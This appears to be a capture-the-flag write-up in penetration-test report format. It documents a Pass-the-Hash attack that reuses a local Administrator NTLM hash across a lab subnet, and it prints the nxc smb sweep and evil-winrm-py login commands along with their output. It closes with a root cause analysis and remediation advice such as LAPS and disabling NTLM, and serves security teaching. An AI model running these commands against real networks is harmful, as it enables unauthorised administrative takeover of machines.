---
subtitle: Baton passer
Type of vulnerabilities: Pass-the-Hash T1550.002, Local admin hash reuse
author: Menoret Titouan, Hamet Hugo
---

## Executive Summary

The NTLM hash of the local `Administrator` account, recovered during the secrets dump in Catastrophic failure, allows us, via the Pass-the-Hash vulnerability, to connect to `Anubis` as `Administrator` without ever knowing the cleartext password.

## Investigation & Technical Analysis

### Technical Incident Overview

Testing reuse of the local administrator NTLM hash recovered previously across the subnet, then connecting via Pass-the-Hash to a second machine confirmed vulnerable.

### Scope & Methodology

> **Prerequisites:**
> -> Having solved Catastrophic failure
> -> Hash: `Administrator:fafb12f22417628bb6422e9bb8686f5c`
> -> Scope: `10.42.0.0/24`

Tools used: `nxc smb` (pass-the-hash), `evil-winrm-py`.

### Attack Chain & Detailed Findings

Using the `Administrator` NTLM hash obtained in Catastrophic failure, we test its reuse across the whole subnet, without knowing the cleartext password:

```
$ nxc smb 10.42.0.0/24 -u Administrator -H 'fafb12f22417628bb6422e9bb8686f5c' --local-auth
```

The hash works on two machines, confirming local administrator account reuse:

```
SMB         10.42.0.102     445    ARGOS            [+] ARGOS\Administrator:fafb12f22417628bb6422e9bb8686f5c (admin)
SMB         10.42.0.130     445    ANUBIS           [+] ANUBIS\Administrator:fafb12f22417628bb6422e9bb8686f5c (admin)
```

Connecting to `ANUBIS` via Pass-the-Hash ([T1550.002](https://attack.mitre.org/techniques/T1550/002/)):

```
$ evil-winrm-py --ip 10.42.0.130 -u Administrator -H 'fafb12f22417628bb6422e9bb8686f5c'
```

We then retrieve the flag:

```
evil-winrm-py PS C:\Users\Administrator\Documents> cd ../Desktop
evil-winrm-py PS C:\Users\Administrator\Desktop> ls

    Directory: C:\Users\Administrator\Desktop

 Mode     LastWriteTime       Length    Name
------    ------------------  ------    ----
-a----    8/10/2026 12:59 AM  64        flag5.txt
```

### Root Cause Analysis

The local `Administrator` account shares the same NTLM hash across several machines on the domain, which allows a Pass-the-Hash attack as soon as a single local administrator hash is compromised.

### Indicators of Compromise

- Reused hash: `Administrator:fafb12f22417628bb6422e9bb8686f5c`
- Hosts involved: `ARGOS` (10.42.0.102, source), `ANUBIS` (10.42.0.130)

## Impact Analysis

Estimated CVSS: [**High (8.0)**](https://nvd.nist.gov/vuln-metrics/cvss/v3-calculator?vector=AV:N%2FAC:H%2FPR:H%2FUI:N%2FS:C%2FC:H%2FI:H%2FA:H&version=3.0)
A compromised local administrator hash enables administrative takeover of multiple domain machines without ever knowing a cleartext password.

## Remediation & Recommendations

- Restrict authentication so that logon is not possible using a hash alone (e.g. disable NTLM where feasible, enforce Kerberos, Restricted Admin mode considerations, Credential Guard).
- Eliminate reuse of the same local administrator hash across multiple machines (deploy LAPS to randomize and rotate local administrator passwords).
